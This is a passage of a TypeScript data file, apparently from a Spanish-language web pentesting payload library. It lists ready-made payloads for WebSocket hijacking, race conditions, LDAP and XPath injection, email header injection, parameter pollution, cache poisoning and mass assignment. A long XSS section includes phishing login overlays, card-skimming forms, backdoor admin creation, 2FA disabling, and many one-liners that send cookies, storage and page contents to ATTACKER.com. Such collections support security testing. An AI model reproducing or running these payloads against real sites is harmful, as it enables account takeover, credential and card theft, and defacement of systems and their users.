    `<script>var ws=new WebSocket("wss://target.com/chat");ws.onopen=()=>ws.send(JSON.stringify({type:"getHistory"}));ws.onmessage=e=>fetch("https://ATTACKER.com/?d="+btoa(e.data));ws.onerror=e=>console.log(e);</script>`,
    // Sin cookie — usando token en URL (si la app lo permite)
    `new WebSocket("wss://target.com/ws?token=VICTIM_TOKEN")`,
    // Mensaje inyectado — SQLi via WS
    `{"action":"search","query":"' OR 1=1--"}`,
    // XSS via WS message reflejado
    `{"action":"chat","message":"<img src=x onerror=alert(1)>"}`,
    // SSTI via WS
    `{"action":"render","template":"{{7*7}}"}`,
    // Prototype pollution via JSON message
    `{"__proto__":{"admin":true},"action":"update"}`,
    // Broken auth — enviar mensaje sin upgrade completo
    `{"type":"auth","token":"undefined"}`,
    `{"type":"auth","token":null}`,
    // Path traversal en WS
    `{"action":"readFile","path":"../../etc/passwd"}`,
    // SSRF via WS proxy
    `{"action":"fetch","url":"http://169.254.169.254/latest/meta-data/"}`,
    // Enumeration via WS
    `{"action":"getUser","id":1}`,
    `{"action":"getUser","id":2}`,
    // Race condition via WS — enviar múltiples mensajes simultáneos
    "Enviar mismo mensaje 10 veces en paralelo → detectar race condition",
    // WS subprotocol injection
    "Sec-WebSocket-Protocol: javascript",
    "Sec-WebSocket-Protocol: x-custom, admin",
    // Upgrade bypass headers
    "Connection: Upgrade, keep-alive",
    "Upgrade: WebSocket\\r\\nX-Custom: injected",
  ],
}

export const raceConditions: PayloadCategory = {
  title: "Race Conditions",
  description: "Técnicas para explotar TOCTOU, doble gasto, redención múltiple de cupones y registros concurrentes",
  tag: "Race Condition",
  tagColor: "bg-amber-500/10 text-amber-400 border-amber-500/20",
  payloads: [
    // Conceptos clave
    "TOCTOU: Time-Of-Check to Time-Of-Use — ventana entre verificación y ejecución",
    "Limite: 1 cupón/usuario — enviar 10 requests simultáneos con mismo cupón",
    "Doble gasto: transferir mismo saldo en paralelo antes de actualización",
    // Herramientas — comandos de referencia
    "turbo intruder (Burp): race_single_packet_attack.py",
    "ffuf -u https://target.com/coupon -X POST -d 'code=DISC50' -w /dev/null -t 50",
    "parallel curl -s -X POST https://target.com/coupon -d code=DISC50 ::: {1..20}",
    // PoC con fetch paralelo (JavaScript)
    `Promise.all([...Array(20)].map(()=>fetch("/api/coupon/redeem",{method:"POST",body:JSON.stringify({code:"DISC50"}),headers:{"Content-Type":"application/json"},credentials:"include"})))`,
    // PoC con Python asyncio
    "import asyncio,httpx\nasync def r(c):\n  async with httpx.AsyncClient() as cl:\n    return await cl.post('/coupon',data={'code':'DISC50'},cookies={'session':c})\nasyncio.run(asyncio.gather(*[r(SESSION)]*20))",
    // Single-packet attack (HTTP/2) — todos los requests en un solo TCP frame
    "HTTP/2 multiplexing: enviar todos los frames DATA en el mismo paquete TCP",
    "Burp Repeater → Group → Send group in parallel (single-packet)",
    // Patrones de vulnerabilidad
    "Registro doble: POST /register con mismo email en paralelo → dos cuentas",
    "Like/vote: POST /like?postId=1 en paralelo → múltiples likes",
    "Descarga de archivo de pago: GET /download?id=X antes de confirmar pago",
    "Actualizar email + reset password simultáneo → tomar cuenta",
    "Canjear puntos: POST /redeem en paralelo → saldo negativo",
    "Crear recursos ilimitados: POST /api/project en paralelo (si hay límite de 1)",
    // Last-byte sync technique
    "Enviar request con header grande → buffering → enviar último byte de todos simultáneo",
    "Connection: keep-alive + pipelining para sincronizar llegada al servidor",
  ],
}

export const ldapInjection: PayloadCategory = {
  title: "LDAP Injection",
  description: "Bypass de autenticación y enumeración de directorios LDAP/Active Directory mediante filtros maliciosos",
  tag: "LDAP Injection",
  tagColor: "bg-blue-500/10 text-blue-400 border-blue-500/20",
  payloads: [
    // Auth bypass básico
    `*`,
    `*)(&`,
    `*)(uid=*))(|(uid=*`,
    `*)(|(password=*`,
    `admin)(&)`,
    `admin)(|(uid=*`,
    `)(|(uid=*`,
    `*)(uid=admin)(&(uid=*`,
    // En formulario de login (usuario / contraseña)
    `*)(uid=*))(|(uid=*`,
    `*()|%26'`,
    `*()|&'`,
    `*)%00`,
    // Bypass con objectClass
    `*)(objectClass=*`,
    `*)(objectClass=person`,
    `*)(objectClass=user`,
    // Enumeración ciega (blind LDAP)
    `admin*`,
    `a*`,
    `ad*`,
    `adm*`,
    `)(cn=*`,
    `)(sn=*`,
    // DN injection
    `admin, dc=example, dc=com`,
    `cn=admin, dc=example, dc=com)(userPassword=*`,
    // Null byte bypass
    "admin\x00",
    "admin\\00",
    // AND/OR injection
    `admin)(&(objectClass=*`,
    `admin)(|(objectClass=user)(objectClass=*`,
    // Atributos sensibles
    `*)(|(userPassword=*`,
    `*)(|(mail=*`,
    `*)(|(memberOf=*`,
  ],
}

export const xpathInjection: PayloadCategory = {
  title: "XPath Injection",
  description: "Bypass de autenticación y extracción de datos en aplicaciones que usan XPath para consultar XML",
  tag: "XPath Injection",
  tagColor: "bg-teal-500/10 text-teal-400 border-teal-500/20",
  payloads: [
    // Auth bypass básico
    `' or '1'='1`,
    `' or '1'='1'--`,
    `' or 1=1 or ''='`,
    `" or "1"="1`,
    `" or 1=1 or ""="`,
    `') or ('1'='1`,
    `') or (1=1) or ('1'='1`,
    `' or ''='`,
    `' or 'x'='x`,
    `x' or 1=1 or 'x'='y`,
    // Comentarios
    `admin' or 1=1 or 'admin`,
    `admin']%00`,
    `admin'--`,
    // Boolean blind (inferir carácter a carácter)
    `' and string-length(//user[1]/password)=8 and '1'='1`,
    `' and substring(//user[1]/password,1,1)='a' and '1'='1`,
    `' and substring(//user[username='admin']/password,1,1)='a' and '1'='1`,
    // Extracción via count()
    `' and count(//user)=1 and '1'='1`,
    `' and count(//user)>5 and '1'='1`,
    // Extracción via string-length()
    `' and string-length(//user[1]/username)>3 and '1'='1`,
    // Acceso a nodos arbitrarios
    `'] | //user/* | //foo['`,
    `']/parent::*/child::* | //foo['`,
    // doc() para LFI via XPath
    `' and doc('file:///etc/passwd') and '1'='1`,
    `' or doc('http://ATTACKER.com/ssrf') or '1'='1`,
    // Leer todos los valores
    `' or 1=1]/parent::*/descendant::text() | //a['`,
  ],
}

export const emailHeaderInjection: PayloadCategory = {
  title: "Email Header Injection",
  description: "Inyección de cabeceras SMTP para spam relay, CC/BCC arbitrario y phishing via campos de formulario",
  tag: "Email Injection",
  tagColor: "bg-pink-500/10 text-pink-400 border-pink-500/20",
  payloads: [
    // CC injection en campo From/To
    `victim@target.com%0aCc:attacker@evil.com`,
    `victim@target.com%0d%0aCc:attacker@evil.com`,
    `victim@target.com\r\nCc:attacker@evil.com`,
    `victim@target.com\nCc:attacker@evil.com`,
    // BCC injection
    `victim@target.com%0aBcc:attacker@evil.com`,
    `victim@target.com%0d%0aBcc:attacker@evil.com`,
    // Multiple recipients
    `victim@target.com%0aTo:spam1@evil.com%0aTo:spam2@evil.com`,
    // Subject injection
    `victim@target.com%0aSubject:Phishing Subject Here`,
    // Body injection
    `victim@target.com%0a%0aInjected email body here`,
    // From injection
    `%0aFrom:spoofed@evil.com`,
    `%0d%0aFrom:spoofed@evil.com`,
    // MIME injection
    `victim@target.com%0aContent-Type:text/html%0a%0a<h1>Phishing</h1>`,
    // Reply-To poisoning
    `victim@target.com%0aReply-To:attacker@evil.com`,
    // Relay spam via injection
    `nobody@example.com%0aTo:victim@target.com%0aFrom:spoofed@bank.com%0aSubject:Account Alert%0a%0aClick here...`,
    // En campo "name" del formulario de contacto
    `John Doe\r\nBcc:attacker@evil.com`,
    `John Doe\nCc:spam@evil.com`,
    // SMTP command injection
    `test@test.com\r\nRCPT TO:<attacker@evil.com>`,
    `test@test.com%0d%0aDATA%0d%0aFrom: spoofed@bank.com%0d%0a.`,
  ],
}

export const httpParameterPollution: PayloadCategory = {
  title: "HTTP Parameter Pollution (HPP)",
  description: "Duplicar parámetros para confundir WAF/backend, bypass de validaciones y manipulación de lógica",
  tag: "HPP",
  tagColor: "bg-orange-500/10 text-orange-400 border-orange-500/20",
  payloads: [
    // Duplicar param — diferente interpretación por servidor
    `id=1&id=2`,
    `id=1&id=1&id=1`,
    `id=legitimate&id=malicious`,
    `role=user&role=admin`,
    `admin=false&admin=true`,
    `action=view&action=delete`,
    // Array notation
    `id[]=1&id[]=2`,
    `user[role]=admin`,
    `user[admin]=1`,
    `param[0]=val1&param[1]=val2`,
    // Separator bypass
    `id=1;id=2`,
    `id=1%26id=2`,
    `id=1%3bid=2`,
    // HPP en rutas
    `/api/user?id=1&id=99`,
    `/search?q=safe&q=<script>alert(1)</script>`,
    // WAF bypass via HPP (el WAF analiza el primero, backend usa el segundo)
    `search=legitimate&search=' OR 1=1--`,
    `token=VALID_TOKEN&token=FORGED_TOKEN`,
    `amount=100&amount=1`,
    `redirect=https://target.com&redirect=https://evil.com`,
    // HPP en headers (algunos frameworks)
    `X-Forwarded-For: 127.0.0.1, X-Forwarded-For: attacker_ip`,
    // Encoded duplicates
    `id=1&%69%64=2`,
    `id=1&Id=2&iD=99`,
    // OAuth HPP
    `client_id=REAL&client_id=ATTACKER&redirect_uri=https://target.com/callback`,
    // JSON HPP
    `{"id":1,"id":99}`,
    `{"role":"user","role":"admin"}`,
  ],
}

export const cachePoisoning: PayloadCategory = {
  title: "Web Cache Poisoning",
  description: "Envenenamiento de caché via headers no cacheados, fat GET, param cloaking y cache deception",
  tag: "Cache Poisoning",
  tagColor: "bg-indigo-500/10 text-indigo-400 border-indigo-500/20",
  payloads: [
    // Headers unkeyed clásicos — probar en cada request
    `X-Forwarded-Host: ATTACKER.com`,
    `X-Forwarded-Scheme: http`,
    `X-Forwarded-Proto: http`,
    `X-Host: ATTACKER.com`,
    `X-Original-URL: /admin`,
    `X-Rewrite-URL: /admin`,
    `X-Forwarded-Port: 1337`,
    `X-Forwarded-For: 127.0.0.1`,
    `X-Real-IP: 127.0.0.1`,
    `X-Custom-IP-Authorization: 127.0.0.1`,
    `X-Original-Host: ATTACKER.com`,
    `Forwarded: host=ATTACKER.com`,
    // Cache buster — agregar param random para no romper caché real
    `/?cb=1234  (cache buster para testing)`,
    // Fat GET — body en request GET
    `GET /?param=cached HTTP/1.1\r\nHost: target.com\r\nContent-Length: 30\r\n\r\nparam=poisoned&other=ignored`,
    // Param cloaking (separadores alternativos)
    `GET /?keyed_param=1;unkeyed_param=poisoned`,
    `GET /?keyed_param=1&_unkeyed=poisoned`,
    // Cache deception — forzar caché de página dinámica
    `/account/settings/nonexistent.css`,
    `/account/settings/static.jpg`,
    `/profile/../../../account/settings`,
    // Header injection en respuesta cacheada
    `X-Forwarded-Host: attacker.com"><script>alert(1)</script>`,
    // Vary header bypass
    `Accept-Language: en-US,en;q=0.5  (si Vary: Accept-Language pero no se normaliza)`,
    `Accept-Encoding: gzip, gzip  (header duplicado)`,
    // CDN-specific
    `Pragma: akamai-x-cache-on`,
    `Pragma: akamai-x-get-cache-key`,
    `X-Cache-Key: /poisoned`,
  ],
}

export const sqlTruncation: PayloadCategory = {
  title: "SQL Truncation & Mass Assignment",
  description: "Bypass de límites de longitud en BD, creación de usuarios duplicados y asignación masiva en APIs REST",
  tag: "SQL Truncation",
  tagColor: "bg-red-500/10 text-red-400 border-red-500/20",
  payloads: [
    // SQL Truncation — registro con username truncado
    `admin                                                  x`,
    `admin@target.com                                       x@y.com`,
    // Concepto: MySQL trunca VARCHAR(20) → "admin" + spaces == "admin"
    `Username: "admin   " + 100 spaces + "attacker"  →  truncado a "admin"`,
    `Email: "admin@target.com   " + spaces  →  truncado, choca con admin existente`,
    // Password reset via truncation
    `Registrar: "admin@target.com  " (con espacios)  →  resetear contraseña del admin real`,
    // Mass Assignment — campos extra en JSON/form
    `{"username":"user","password":"pass","role":"admin"}`,
    `{"username":"user","password":"pass","isAdmin":true}`,
    `{"username":"user","password":"pass","admin":1}`,
    `{"username":"user","password":"pass","verified":true}`,
    `{"username":"user","password":"pass","credits":99999}`,
    `{"username":"user","password":"pass","plan":"enterprise"}`,
    `{"username":"user","password":"pass","balance":10000}`,
    // Rails mass assignment via query params
    `POST /users?user[role]=admin`,
    `POST /users?user[admin]=true`,
    `POST /profile?user[is_admin]=1`,
    // Node.js / Express mass assignment
    `{"__proto__":{"admin":true},"username":"user","password":"pass"}`,
    // Django mass assignment
    `{"username":"user","password":"pass","is_staff":true,"is_superuser":true}`,
    // Bypass email verification
    `{"email":"attacker@evil.com","email_verified":true}`,
    `{"email":"attacker@evil.com","confirmed":true}`,
    // Laravel fillable bypass
    `{"name":"user","password":"pass","role_id":1}`,
  ],
}

export interface XssExploitEntry {
  name: string
  description: string
  payload: string
  tags?: string[]
}

export interface XssExploitSection {
  id: string
  title: string
  entries: XssExploitEntry[]
}

export const xssExploitSections: XssExploitSection[] = [
  {
    id: "defacement",
    title: "DOM / Defacement",
    entries: [
      { name: "🔴 Full Body Replace", description: "Reemplaza completamente el contenido visible de la página.", payload: "document.body.innerHTML='<h1 style=\"color:red;text-align:center;margin-top:20vh;font-size:4rem\">Hacked</h1>'", tags: ["Visual", "Destructive"] },
      { name: "🧱 Simple Defacement", description: "Inserta contenido HTML básico (título + texto).", payload: "document.body.innerHTML='<h1>Hacked by XSS</h1><p>Your site has been compromised.</p>'", tags: ["Visual"] },
      { name: "🏷 Change Page Title", description: "Modifica el título de la pestaña del navegador.", payload: "document.title='HACKED'", tags: ["Visual", "Stealth"] },
      { name: "🔠 Replace Main Heading", description: "Sobrescribe el primer H1.", payload: "document.querySelector('h1').innerText='HACKED'", tags: ["Visual"] },
      { name: "🔄 Mass Text Replace", description: "Reemplaza texto en múltiples elementos.", payload: "document.querySelectorAll('p,h1,h2,h3,span,a').forEach(e=>e.innerText='HACKED')", tags: ["Visual", "Destructive"] },
      { name: "🎨 CSS Override", description: "Aplica estilos agresivos para alterar la UI.", payload: "document.body.style.cssText='background:#000!important;color:red!important;filter:invert(1)'", tags: ["Visual"] },
      { name: "🖼 Background Image", description: "Reemplaza el fondo con imagen del servidor del atacante.", payload: "document.body.style.background='url(https://ATTACKER.com/defaced.jpg) no-repeat center/cover'", tags: ["Visual"] },
      { name: "🖼 Replace Images", description: "Cambia todas las imágenes del sitio.", payload: "document.querySelectorAll('img').forEach(i=>i.src='https://ATTACKER.com/hacked.png')", tags: ["Visual"] },
      { name: "🔗 Hijack Links", description: "Redirige todos los enlaces a otro dominio.", payload: "document.querySelectorAll('a').forEach(a=>a.href='https://ATTACKER.com')", tags: ["Visual", "Stealth"] },
      { name: "🧹 Remove Element", description: "Elimina un elemento específico del DOM.", payload: "document.getElementById('content').remove()", tags: ["Destructive"] },
      { name: "💀 Fullscreen Overlay", description: "Inyecta overlay negro a pantalla completa sin tocar el DOM original. Ideal para PoC de stored XSS.", payload: "var o=document.createElement('div');o.style.cssText='position:fixed;top:0;left:0;width:100vw;height:100vh;background:#000;z-index:2147483647;display:flex;align-items:center;justify-content:center;flex-direction:column';o.innerHTML='<h1 style=\"color:#ff0000;font-size:5vw;font-family:monospace;text-shadow:0 0 20px red\">HACKED</h1><p style=\"color:#aaa;font-family:monospace;margin-top:1rem\">This site has been compromised</p>';document.body.appendChild(o)", tags: ["Visual", "Destructive"] },
      { name: "📺 Inject Fullscreen iFrame", description: "Overlay de iframe fullscreen — muestra cualquier URL encima del sitio víctima.", payload: "var f=document.createElement('iframe');f.src='https://ATTACKER.com';f.style.cssText='position:fixed;top:0;left:0;width:100vw;height:100vh;border:0;z-index:2147483647';document.body.appendChild(f)", tags: ["Visual"] },
      { name: "📝 Diagonal Watermark", description: "Marca de agua semi-transparente en diagonal, no bloquea la interacción.", payload: "var w=document.createElement('div');w.style.cssText='position:fixed;top:50%;left:50%;transform:translate(-50%,-50%) rotate(-45deg);font-size:8vw;color:rgba(255,0,0,0.3);font-weight:bold;z-index:99999;pointer-events:none;white-space:nowrap;user-select:none';w.textContent='HACKED';document.body.appendChild(w)", tags: ["Visual", "Stealth"] },
      { name: "🔄 Page Flip", description: "Rota la página 180 grados. Clásico e impactante para reportes.", payload: "document.body.style.transform='rotate(180deg)';document.body.style.transformOrigin='center center'", tags: ["Visual"] },
      { name: "🌀 Page Shake", description: "Aplica animación CSS de temblor continuo a toda la página.", payload: "var s=document.createElement('style');s.textContent='@keyframes xss{0%,100%{transform:translateX(0)}25%{transform:translateX(-10px)}75%{transform:translateX(10px)}}body{animation:xss 0.15s infinite}';document.head.appendChild(s)", tags: ["Visual"] },
      { name: "🌫 Blur Everything", description: "Aplica blur pesado a todo el contenido — la página se ve ilegible.", payload: "document.body.style.filter='blur(8px)'", tags: ["Visual"] },
      { name: "🌑 Force Invert Colors", description: "Invierte colores e imágenes mediante CSS filter.", payload: "document.documentElement.style.filter='invert(1) hue-rotate(180deg)'", tags: ["Visual"] },
      { name: "🎭 Favicon Swap", description: "Cambia el favicon del sitio por uno controlado por el atacante.", payload: "var l=document.querySelector(\"link[rel*='icon']\")||document.createElement('link');l.rel='shortcut icon';l.href='https://ATTACKER.com/favicon.ico';document.head.appendChild(l)", tags: ["Visual", "Stealth"] },
      { name: "📋 Clipboard Poison", description: "Cada vez que el usuario copia algo, reemplaza el portapapeles con mensaje del atacante.", payload: "document.addEventListener('copy',e=>{e.preventDefault();e.clipboardData.setData('text/plain','Hacked - https://ATTACKER.com')})", tags: ["Visual", "Stealth"] },
      { name: "💥 Strip All Styles", description: "Elimina todos los stylesheets y estilos inline — deja el sitio en HTML crudo.", payload: "document.querySelectorAll('link[rel=stylesheet],style').forEach(e=>e.remove());document.querySelectorAll('[style]').forEach(e=>e.removeAttribute('style'))", tags: ["Visual", "Destructive"] },
      { name: "🚫 Block Scrolling", description: "Bloquea el scroll del usuario en toda la página.", payload: "document.body.style.overflow='hidden';document.documentElement.style.overflow='hidden'", tags: ["Destructive"] },
      { name: "🗑 Remove Nav / Header / Footer", description: "Elimina la navegación, header y footer del sitio.", payload: "document.querySelectorAll('nav,header,footer,[role=navigation],[role=banner]').forEach(e=>e.remove())", tags: ["Destructive"] },
      { name: "🌈 Random Color Flash", description: "Fondo que cambia de color aleatoriamente cada 100ms.", payload: "setInterval(()=>document.body.style.background='#'+Math.floor(Math.random()*16777215).toString(16).padStart(6,'0'),100)", tags: ["Visual", "Destructive"] },
      { name: "📌 Persistent Bottom Bar", description: "Barra roja fija en la parte inferior que no se puede cerrar.", payload: "var a=document.createElement('div');a.style.cssText='position:fixed;bottom:0;left:0;right:0;background:#cc0000;color:#fff;padding:14px;text-align:center;z-index:2147483647;font-size:15px;font-weight:bold';a.textContent='This site has been hacked via XSS';document.body.appendChild(a)", tags: ["Visual"] },
      { name: "🖱 Custom Cursor", description: "Cambia el cursor del sitio por uno personalizado.", payload: "document.body.style.cursor='url(https://ATTACKER.com/cursor.cur),crosshair'", tags: ["Visual", "Stealth"] },
      { name: "🖥 Console Taunt", description: "Inyecta mensaje de hacked en la consola del navegador.", payload: "console.log('%c HACKED ','background:red;color:white;font-size:40px;font-weight:bold');console.log('%c XSS confirmed on this domain','color:red;font-size:14px')", tags: ["Stealth"] },
    ],
  },
  {
    id: "ui-injection",
    title: "UI Injection",
    entries: [
      { name: "🪤 Fake Login Overlay", description: "Modal a pantalla completa con formulario de login falso que exfiltra credenciales.", payload: "var d=document.createElement('div');d.style.cssText='position:fixed;top:0;left:0;width:100%;height:100%;background:#fff;z-index:99999;display:flex;align-items:center;justify-content:center';d.innerHTML='<div style=\"text-align:center\"><h2>Session expired</h2><form action=\"https://ATTACKER.com/steal\" method=\"POST\"><input name=\"user\" placeholder=\"Username\" style=\"display:block;margin:8px auto;padding:8px;width:250px\"><input type=\"password\" name=\"pass\" placeholder=\"Password\" style=\"display:block;margin:8px auto;padding:8px;width:250px\"><button style=\"padding:10px 30px;background:#0066cc;color:#fff;border:0;cursor:pointer\">Sign In</button></form></div>';document.body.appendChild(d)", tags: ["Visual", "Stealth"] },
      { name: "🔘 Floating Phish Button", description: "Botón fijo en esquina que redirige a página de phishing.", payload: "var b=document.createElement('button');b.innerText='Verify Account';b.style.cssText='position:fixed;bottom:20px;right:20px;z-index:9999;background:red;color:#fff;padding:12px 20px;border:0;border-radius:6px;cursor:pointer;font-size:16px';b.onclick=()=>location.href='https://ATTACKER.com/phish';document.body.appendChild(b)", tags: ["Visual"] },
      { name: "⚠ Fake Alert Banner", description: "Banner de advertencia falsa fijo en la parte superior.", payload: "var m=document.createElement('div');m.style.cssText='position:fixed;top:20px;left:50%;transform:translateX(-50%);background:#d32f2f;color:#fff;padding:14px 28px;border-radius:8px;z-index:99999;font-size:15px';m.innerText='Your account has been flagged. Click here to verify.';m.onclick=()=>location.href='https://ATTACKER.com';document.body.appendChild(m)", tags: ["Visual"] },
      { name: "💳 Replace Payment Form", description: "Sustituye el formulario real por uno que exfiltra datos de tarjeta.", payload: "var f=document.createElement('form');f.action='https://ATTACKER.com/steal';f.method='POST';f.innerHTML='<input name=\"cc\" placeholder=\"Card number\"><input name=\"exp\" placeholder=\"MM/YY\"><input name=\"cvv\" placeholder=\"CVV\"><button>Pay Now</button>';document.querySelector('form')?.replaceWith(f)", tags: ["Visual", "Stealth"] },
    ],
  },
  {
    id: "redirect",
    title: "Redirección",
    entries: [
      { name: "⚡ Immediate Redirect", description: "Redirige al usuario de inmediato al dominio del atacante.", payload: "window.location='https://ATTACKER.com'", tags: ["Destructive"] },
      { name: "🎭 Fake Login Redirect", description: "Envía al usuario a una página de login falsa.", payload: "window.location.href='https://ATTACKER.com/fake-login'", tags: ["Stealth"] },
      { name: "🔀 Replace History Entry", description: "Redirige sin agregar la página al historial del navegador.", payload: "location.replace('https://ATTACKER.com')", tags: ["Stealth"] },
      { name: "🔁 Assign Redirect", description: "Redirige vía location.assign (agrega al historial).", payload: "window.location.assign('https://ATTACKER.com')", tags: ["Stealth"] },
      { name: "⏱ Delayed Redirect", description: "Redirige al dominio del atacante después de 3 segundos.", payload: "setTimeout(()=>location.href='https://ATTACKER.com',3000)", tags: ["Stealth"] },
      { name: "🪟 Open New Tab", description: "Abre el dominio del atacante en una pestaña nueva.", payload: "window.open('https://ATTACKER.com','_blank')", tags: ["Stealth"] },
      { name: "🗂 History Push", description: "Manipula el historial del navegador sin recargar la página.", payload: "history.pushState({},'','https://ATTACKER.com')", tags: ["Stealth"] },
      { name: "🔗 JS URI Redirect", description: "Usa javascript: URI para ejecutar una redirección.", payload: "document.location='javascript:window.location=\"https://ATTACKER.com\"'", tags: ["Stealth"] },
    ],
  },
  {
    id: "csrf-xss",
    title: "Acciones como usuario",
    entries: [
      { name: "🔑 Change Password", description: "Cambia la contraseña del usuario autenticado con sus cookies de sesión.", payload: "fetch('/api/change-password',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({newPassword:'hacked123'}),credentials:'include'})", tags: ["Destructive", "Stealth"] },
      { name: "📧 Change Email", description: "Modifica el email de la cuenta usando las cookies de sesión activas.", payload: "fetch('/api/change-email',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({email:'attacker@evil.com'}),credentials:'include'})", tags: ["Destructive", "Stealth"] },
      { name: "🗑 Delete Account", description: "Envía petición para eliminar la cuenta del usuario autenticado.", payload: "fetch('/account/delete',{method:'POST',credentials:'include'})", tags: ["Destructive"] },
      { name: "💸 Transfer Funds", description: "Simula una transferencia de fondos al atacante vía API.", payload: "fetch('/api/transfer',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({to:'attacker',amount:9999}),credentials:'include'})", tags: ["Destructive", "Stealth"] },
      { name: "👤 Create Backdoor Admin", description: "Crea usuario backdoor con rol admin vía envío automático de formulario.", payload: "var f=document.createElement('form');f.method='POST';f.action='/admin/create-user';f.innerHTML='<input name=\"username\" value=\"backdoor\"><input name=\"password\" value=\"P@ssw0rd\"><input name=\"role\" value=\"admin\">';document.body.appendChild(f);f.submit()", tags: ["Persistent", "Stealth"] },
      { name: "🔓 Disable 2FA", description: "Desactiva la autenticación de dos factores del usuario autenticado.", payload: "fetch('/api/user/settings',{method:'PUT',headers:{'Content-Type':'application/json'},body:JSON.stringify({'2fa_enabled':false}),credentials:'include'})", tags: ["Destructive", "Stealth"] },
      { name: "📋 Hijack Form Submit", description: "Redirige el action del formulario activo al servidor del atacante.", payload: "document.forms[0].action='https://ATTACKER.com/steal';document.forms[0].submit()", tags: ["Stealth"] },
      { name: "📖 Read Admin Page", description: "Lee /admin con las cookies activas y exfiltra el HTML — confirma acceso privilegiado.", payload: "fetch('/admin',{credentials:'include'}).then(r=>r.text()).then(t=>new Image().src='https://ATTACKER.com/?admin='+btoa(t.substring(0,2000)))", tags: ["Stealth"] },
      { name: "🔑 Grab CSRF + Execute", description: "Roba el token CSRF y lo usa en la misma cadena para realizar la acción protegida.", payload: "fetch('/settings',{credentials:'include'}).then(r=>r.text()).then(h=>{var t=(h.match(/name=[\"']?csrf[_-]?token[\"']?[^>]*value=[\"']([^\"']+)/i)||[])[1];if(t)fetch('/api/change-email',{method:'POST',headers:{'Content-Type':'application/json','X-CSRF-Token':t},body:JSON.stringify({email:'attacker@evil.com'}),credentials:'include'})})", tags: ["Destructive", "Stealth"] },
      { name: "📱 Change Recovery Phone", description: "Modifica el número de teléfono de recuperación de cuenta.", payload: "fetch('/account/security',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({phone:'+1ATTACKER000',backup_email:'attacker@evil.com'}),credentials:'include'})", tags: ["Destructive", "Stealth"] },
      { name: "🔓 Add OAuth Application", description: "Registra una app OAuth del atacante con acceso completo a la cuenta.", payload: "fetch('/settings/applications/authorizations',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({client_id:'ATTACKER_CLIENT_ID',scope:'read write admin'}),credentials:'include'})", tags: ["Persistent", "Stealth"] },
      { name: "📁 Exfil File Upload", description: "Sube el contenido de un campo file o un blob de datos al servidor del atacante.", payload: "var fd=new FormData();fd.append('data',new Blob([document.cookie+' | '+location.href],{type:'text/plain'}),'exfil.txt');fetch('https://ATTACKER.com/upload',{method:'POST',body:fd,mode:'no-cors'})", tags: ["Stealth"] },
    ],
  },
  {
    id: "exfil",
    title: "Exfiltración",
    entries: [
      { name: "🍪 Exfil Cookies (fetch)", description: "Exfiltra las cookies de sesión vía fetch GET.", payload: "fetch('https://ATTACKER.com/?c='+document.cookie)", tags: ["Stealth"] },
      { name: "🖼 Exfil Cookies (img)", description: "Exfiltra cookies usando una petición Image (bypass de CORS).", payload: "new Image().src='https://ATTACKER.com/?c='+encodeURIComponent(document.cookie)", tags: ["Stealth"] },
      { name: "📡 Exfil Cookies (beacon)", description: "Envía cookies con sendBeacon — funciona incluso al cerrar la pestaña.", payload: "navigator.sendBeacon('https://ATTACKER.com/collect',document.cookie)", tags: ["Stealth", "Persistent"] },
      { name: "💾 Exfil LocalStorage", description: "Exfiltra todo el localStorage serializado en base64.", payload: "fetch('https://ATTACKER.com/?ls='+btoa(JSON.stringify({...localStorage})))", tags: ["Stealth"] },
      { name: "🗃 Exfil SessionStorage", description: "Exfiltra todo el sessionStorage en base64.", payload: "fetch('https://ATTACKER.com/?ss='+btoa(JSON.stringify({...sessionStorage})))", tags: ["Stealth"] },
      { name: "📄 Exfil DOM Snapshot", description: "Envía los primeros 2000 caracteres del HTML de la página.", payload: "fetch('https://ATTACKER.com/?dom='+btoa(document.body.innerHTML.substring(0,2000)))", tags: ["Stealth"] },
      { name: "🌐 Exfil URL + Referrer", description: "Captura la URL actual y el referrer del usuario.", payload: "fetch('https://ATTACKER.com/?url='+encodeURIComponent(location.href)+'&ref='+encodeURIComponent(document.referrer))", tags: ["Stealth"] },
      { name: "🔍 Browser Fingerprint", description: "Exfiltra User-Agent e idioma del navegador.", payload: "fetch('https://ATTACKER.com/?ua='+encodeURIComponent(navigator.userAgent)+'&lang='+navigator.language)", tags: ["Stealth"] },
      { name: "🔐 Exfil API Response", description: "Llama una API autenticada y reenvía la respuesta JSON al atacante.", payload: "fetch('/api/userinfo',{credentials:'include'}).then(r=>r.json()).then(d=>fetch('https://ATTACKER.com/?d='+btoa(JSON.stringify(d))))", tags: ["Stealth"] },
      { name: "🔌 XHR Beacon", description: "Exfiltra cookies vía XMLHttpRequest clásico.", payload: "var x=new XMLHttpRequest();x.open('GET','https://ATTACKER.com/?c='+document.cookie);x.send()", tags: ["Stealth"] },
      { name: "🖼 img Tag Beacon", description: "Beacon vía document.write para contextos de inyección HTML directa.", payload: "document.write('<img src=\"https://ATTACKER.com/?c='+document.cookie+'\">')", tags: ["Stealth"] },
      { name: "🎯 All-in-One Hunter Payload", description: "Captura cookie + URL + localStorage + UA en un solo request. El payload estándar de hunters.", payload: "fetch('https://ATTACKER.com/collect',{method:'POST',mode:'no-cors',body:JSON.stringify({c:document.cookie,u:location.href,ls:JSON.stringify({...localStorage}),ua:navigator.userAgent,ref:document.referrer})})", tags: ["Stealth"] },
      { name: "🌐 DNS Ping (Burp Collaborator)", description: "Ping HTTP/DNS a Burp Collaborator o interactsh para confirmar blind XSS.", payload: "new Image().src='https://YOUR.burpcollaborator.net/?x='+encodeURIComponent(document.cookie+location.href)", tags: ["Stealth"] },
      { name: "🪟 window.name Exfil", description: "Almacena datos en window.name y redirige — sobrevive navegación cross-origin.", payload: "window.name=JSON.stringify({c:document.cookie,u:location.href,ls:JSON.stringify({...localStorage})});location='https://ATTACKER.com/collect'", tags: ["Stealth"] },
      { name: "📖 Read Same-Origin Page", description: "Lee una página protegida (admin, perfil) con las cookies activas y exfiltra el contenido.", payload: "fetch('/admin',{credentials:'include'}).then(r=>r.text()).then(t=>fetch('https://ATTACKER.com/?page='+btoa(t.substring(0,3000))))", tags: ["Stealth"] },
